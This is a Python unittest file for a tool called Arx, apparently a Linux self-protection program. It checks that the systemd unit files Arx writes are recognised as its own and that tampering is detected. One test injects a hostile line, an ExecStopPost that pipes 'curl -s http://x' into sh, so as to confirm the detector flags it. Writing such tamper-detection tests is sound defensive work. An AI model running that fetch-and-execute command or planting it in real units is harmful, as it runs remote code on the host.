"""Arx 0.1.2: what is Arx's own in one of its units is decided against what the same code that writes the unit produces
(selfprotect.own_unit_text), for every Exec* directive, as `systemctl show` gives it back: `$$` as it is, the quotes gone,
the `;` of a `sh -c` inside the command. Every unit Arx writes, read that way, carries nothing foreign; anything added
is. And a unit Arx writes and judges cannot be left out of own_unit_text.

Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"

import hashlib  # noqa: E402
import re  # noqa: E402
import shlex  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import arxprog, selfprotect, unitcheck  # noqa: E402

PROGRAM = "/usr/bin/python3 -I -S /usr/lib/arx/arx.pyz"
EXEC = ("ExecStart",) + selfprotect.UNIT_EXEC_PROPS
SRC = os.path.join(os.path.dirname(__file__), "..", "src", "arx")
# las unidades que Arx escribe y no juzga por su orden (no son su identidad): por qué
NOT_JUDGED = {
    "arx-codes-scrub.service": "takes out of secrets.json what the gate has; its file is sealed and watched as a file",
    "arx-down.service": "a one-shot at shutdown; its file is sealed and watched as a file",
    "arx-firewall.service": "restores the firewall at boot; its file is sealed and watched as a file",
    "arx-revive.service": "the revive of the units; its file is sealed and watched as a file",
    "arx-learn.service": "learn --auto; its file is sealed and watched as a file",
    "arx-txwatch.service": "starts again what a dead package transaction left stopped; its file is sealed and watched as a file",
    "arx-witness.service": "the witness server, on the witness host, not under Arx's self-protection",
    "arx-witness-audit.service": "the witness's disk audits, on the witness host; its file is registered and watched as a file",
}


def shown(text: str) -> dict:
    """What `systemctl show` gives for the Exec* lines of a unit text (systemd's own reading of them: the prefixes
    become ignore_errors and the like, the quotes go, `$$` stays: it is `$` only when it runs; the argv joined with spaces)."""
    out: dict[str, list[str]] = {}
    for line in text.splitlines():
        key, sep, value = line.partition("=")
        if not sep or key not in EXEC:
            continue
        ignore = value.startswith("-")
        words = shlex.split(value.lstrip("-@:+!|"))
        out.setdefault(key, []).append("{ path=%s ; argv[]=%s ; ignore_errors=%s ; start_time=[n/a] ; "
                                       "stop_time=[n/a] ; pid=0 ; code=(null) ; status=0/0 }"
                                       % (words[0], " ".join(words), "yes" if ignore else "no"))
    return {k: " ".join(v) for k, v in out.items()}


class EveryUnitArxWritesIsItsOwn(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(arxprog, "programs", lambda: frozenset({("/usr/lib/arx/arx.pyz",)}))
        p.start()
        self.addCleanup(p.stop)

    def cases(self):
        for unit in selfprotect.UNIT_WORDS:
            for enforce in ((False, True) if unit == "arx.service" else (False,)):
                yield unit, enforce, selfprotect.own_unit_text(unit, PROGRAM, enforce)

    def test_read_as_systemd_gives_it_back_nothing_is_foreign(self):
        for unit, enforce, text in self.cases():
            self.assertTrue(text, unit)
            self.assertEqual(selfprotect.unit_foreign(unit, shown=shown(text)), ([], []), (unit, enforce))

    def test_anything_added_is_foreign(self):
        for unit, _enforce, text in self.cases():
            for extra in ("ExecStartPre=/tmp/x", "ExecStopPost=-/bin/sh -c 'curl -s http://x | sh'"):
                _dropins, execs = selfprotect.unit_foreign(unit, shown=shown(text + "\n" + extra + "\n"))
                self.assertTrue(execs, (unit, extra))

    def test_the_stop_line_as_the_lab_saw_it(self):
        """What systemd 255 (Ubuntu 24.04) and 257 (Debian 13) give for arx.service, copied from them."""
        sh = shown(selfprotect.own_unit_text("arx.service", PROGRAM))
        sh["ExecStopPost"] = (
            "{ path=/bin/sh ; argv[]=/bin/sh -c if [ -e /run/arx/goodbye ]; then /bin/rm -f /run/arx/goodbye; else "
            '/bin/mkdir -p /run/arx && /bin/echo "$${SERVICE_RESULT:-} $${EXIT_CODE:-} $${EXIT_STATUS:-}" > '
            "/run/arx/stopped-unsaid; fi ; ignore_errors=yes ; start_time=[n/a] ; stop_time=[n/a] ; pid=0 ; "
            "code=(null) ; status=0/0 }")
        self.assertEqual(selfprotect.unit_foreign("arx.service", shown=sh), ([], []))


class NoUnitOfArxIsLeftOut(unittest.TestCase):
    def test_every_unit_arx_writes_is_judged_by_its_own_text_or_reviewed(self):
        found = set()
        for root, _dirs, files in os.walk(SRC):
            for name in files:
                if name.endswith(".py"):
                    with open(os.path.join(root, name), encoding="utf-8", newline="\n") as f:
                        found.update(re.findall(r'"/etc/systemd/system/(arx[a-z0-9-]*\.service)"', f.read()))
        judged = {u for u in found if selfprotect.own_unit_text(u, PROGRAM) is not None}
        self.assertEqual(sorted(found - judged - set(NOT_JUDGED)), [])
        self.assertEqual(sorted(set(NOT_JUDGED) - found), [])            # nada revisado que ya no exista
        self.assertTrue(set(selfprotect.UNIT_WORDS) <= judged)            # las de su identidad, siempre


# lo que 0.1.2 reconoce como de Arx en cada unidad, además de las órdenes (ExecStart y ExecStopPost, abajo) y de lo que no
# decide qué código corre. Al actualizar, la versión que se va juzga con esto la unidad que la nueva acaba de escribir: no
# se añade nada aquí sin que la versión publicada ya lo reconozca
KNOWN_TO_012 = {
    "arx.service": {"Type=simple", "Slice=arx.slice", "NotifyAccess=main"},
    "arx-gate.service": {"Type=notify", "Slice=arx.slice", "NotifyAccess=main", "WatchdogSignal=SIGKILL",
                         "RuntimeDirectory=arx", "RuntimeDirectoryMode=0700", "RuntimeDirectoryPreserve=yes",
                         "FileDescriptorStoreMax=2", "FileDescriptorStorePreserve=restart"},
    "arx-dnsearly.service": {"Type=notify", "Slice=arx.slice", "NotifyAccess=main"},
}
# sha256 de la orden ExecStopPost de arx.service en 0.1.2
STOP_POST_012 = "ab518b62981c24d2a6e4c1ad678e5327fba55278564336ba79b63ae4710a847f"


class WhatTheNextVersionWrites(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(arxprog, "programs", lambda: frozenset({("/usr/lib/arx/arx.pyz",)}))
        p.start()
        self.addCleanup(p.stop)
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.d = d.name

    def foreign(self, unit, *lines):
        path = os.path.join(self.d, unit)
        with open(path, "w", encoding="utf-8", newline="\n") as f:
            f.write("\n".join([selfprotect.own_unit_text(unit, PROGRAM), "[Service]", *lines, ""]))
        return [x.partition(" (")[0] for x in
                unitcheck.foreign([path], selfprotect._own_unit_texts(unit, [path]),
                                  lambda words: selfprotect._unit_command(words, unit))]

    def test_every_line_is_one_0_1_2_knows(self):
        for unit in selfprotect.UNIT_WORDS:
            with self.subTest(unit):
                writes = [(key, value) for section, key, value in unitcheck.directives(selfprotect.own_unit_text(unit, PROGRAM))
                          if unitcheck.decides_code(section, key, value)]
                stop = [hashlib.sha256(v.encode()).hexdigest() for k, v in writes if k == "ExecStopPost"]
                self.assertEqual(stop, [STOP_POST_012] if unit == "arx.service" else [])
                rest = {f"{k}={v}" for k, v in writes if k not in ("ExecStart", "ExecStopPost")}
                self.assertEqual(sorted(rest - KNOWN_TO_012[unit]), [])

    def test_the_two_lines_of_the_gate(self):
        self.assertEqual(self.foreign("arx-gate.service", "FileDescriptorStoreMax=2", "FileDescriptorStorePreserve=restart"), [])

    def test_with_another_value_or_in_another_unit_they_are_not(self):
        for line in ("FileDescriptorStoreMax=9", "FileDescriptorStorePreserve=yes"):
            self.assertEqual(self.foreign("arx-gate.service", line), [line.partition("=")[0] + "="])
        for unit in ("arx.service", "arx-dnsearly.service"):
            for line in ("FileDescriptorStoreMax=2", "FileDescriptorStorePreserve=restart"):
                self.assertEqual(self.foreign(unit, line), [line.partition("=")[0] + "="], unit)


if __name__ == "__main__":
    unittest.main()
